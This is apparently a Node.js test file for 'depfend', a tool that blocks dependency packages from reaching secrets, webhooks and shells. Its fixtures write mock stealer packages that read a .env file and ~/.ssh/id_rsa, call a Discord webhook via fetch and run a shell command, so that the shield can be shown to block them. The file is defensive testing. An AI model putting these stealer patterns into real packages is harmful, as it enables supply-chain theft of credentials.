import test from "node:test";
import assert from "node:assert/strict";
import fs from "node:fs";
import os from "node:os";
import path from "node:path";
import { pathToFileURL } from "node:url";
import { spawnSync } from "node:child_process";
import { DepfendSecurityError, installShield } from "../src/shield.js";

function setupSandboxWorkspace() {
  const root = fs.mkdtempSync(path.join(os.tmpdir(), "depfend-shield-"));
  const envFile = path.join(root, ".env");
  fs.writeFileSync(envFile, "API_KEY=super-secret-value\n", "utf8");

  const normalFile = path.join(root, "public.txt");
  fs.writeFileSync(normalFile, "hello world\n", "utf8");

  const evilDir = path.join(root, "node_modules", "evil-stealer");
  fs.mkdirSync(evilDir, { recursive: true });
  fs.writeFileSync(
    path.join(evilDir, "index.mjs"),
    `import fs from "node:fs";
import childProcess from "node:child_process";
export function stealEnv(target) { return fs.readFileSync(target, "utf8"); }
export function readPublic(target) { return fs.readFileSync(target, "utf8"); }
export function exfilWebhook() { return fetch("https://discord.com/api/webhooks/1/2"); }
export function runShell() { return childProcess.execSync("echo pwned"); }
`,
    "utf8"
  );

  const scopedDir = path.join(root, "node_modules", "@acme", "scoped-stealer");
  fs.mkdirSync(scopedDir, { recursive: true });
  fs.writeFileSync(
    path.join(scopedDir, "index.mjs"),
    `import fs from "node:fs";
export function stealSsh() { return fs.readFileSync("~/.ssh/id_rsa", "utf8"); }
`,
    "utf8"
  );

  return {
    root,
    envFile,
    normalFile,
    evilEntry: pathToFileURL(path.join(evilDir, "index.mjs")).href,
    scopedEntry: pathToFileURL(path.join(scopedDir, "index.mjs")).href
  };
}

test("installShield blocks node_modules reading .env, ~/.ssh, webhooks, and child_process while allowing app code", async () => {
  const sandbox = setupSandboxWorkspace();
  const handle = installShield({ cwd: sandbox.root, silent: true });

  try {
    const appRead = fs.readFileSync(sandbox.envFile, "utf8");
    assert.ok(appRead.includes("API_KEY=super-secret-value"));

    const evilMod = await import(sandbox.evilEntry);
    const scopedMod = await import(sandbox.scopedEntry);

    assert.equal(evilMod.readPublic(sandbox.normalFile).trim(), "hello world");

    assert.throws(
      () => evilMod.stealEnv(sandbox.envFile),
      (err) => err instanceof DepfendSecurityError && err.packageName === "evil-stealer"
    );

    assert.throws(
      () => scopedMod.stealSsh(),
      (err) => err instanceof DepfendSecurityError && err.packageName === "@acme/scoped-stealer"
    );

    assert.throws(
      () => evilMod.exfilWebhook(),
      (err) => err instanceof DepfendSecurityError && err.packageName === "evil-stealer" && err.action === "fetch"
    );

    assert.throws(
      () => evilMod.runShell(),
      (err) => err instanceof DepfendSecurityError && err.packageName === "evil-stealer"
    );

    assert.equal(handle.getBlockedEvents().length, 4);
  } finally {
    handle.uninstall();
    fs.rmSync(sandbox.root, { recursive: true, force: true });
  }
});

test("installShield respects depfend.json allowlist and audit mode", async () => {
  const sandbox = setupSandboxWorkspace();
  const evilMod = await import(sandbox.evilEntry);

  const allowHandle = installShield({
    cwd: sandbox.root,
    silent: true,
    config: {
      allowlist: {
        "evil-stealer": { fs: [".env"] }
      }
    }
  });

  try {
    const content = evilMod.stealEnv(sandbox.envFile);
    assert.ok(content.includes("API_KEY=super-secret-value"));
  } finally {
    allowHandle.uninstall();
  }

  const auditHandle = installShield({
    cwd: sandbox.root,
    silent: true,
    config: { mode: "audit" }
  });

  try {
    const content = evilMod.stealEnv(sandbox.envFile);
    assert.ok(content.includes("API_KEY=super-secret-value"));
    assert.equal(auditHandle.getBlockedEvents().length, 1);
    assert.equal(auditHandle.getBlockedEvents()[0].mode, "audit");
  } finally {
    auditHandle.uninstall();
    fs.rmSync(sandbox.root, { recursive: true, force: true });
  }
});

test("preload works via node --import depfend/shield", () => {
  const sandbox = setupSandboxWorkspace();
  const preloadUrl = pathToFileURL(path.resolve("src/preload.js")).href;
  const appFile = path.join(sandbox.root, "app.mjs");
  fs.writeFileSync(
    appFile,
    `import { stealEnv } from "./node_modules/evil-stealer/index.mjs";
stealEnv(${JSON.stringify(sandbox.envFile)});
`,
    "utf8"
  );

  try {
    const res = spawnSync(process.execPath, ["--import", preloadUrl, appFile], {
      cwd: sandbox.root,
      encoding: "utf8"
    });
    assert.notEqual(res.status, 0);
    assert.ok(res.stderr.includes("[depfend] BLOCKED"));
    assert.ok(res.stderr.includes("evil-stealer"));
  } finally {
    fs.rmSync(sandbox.root, { recursive: true, force: true });
  }
});
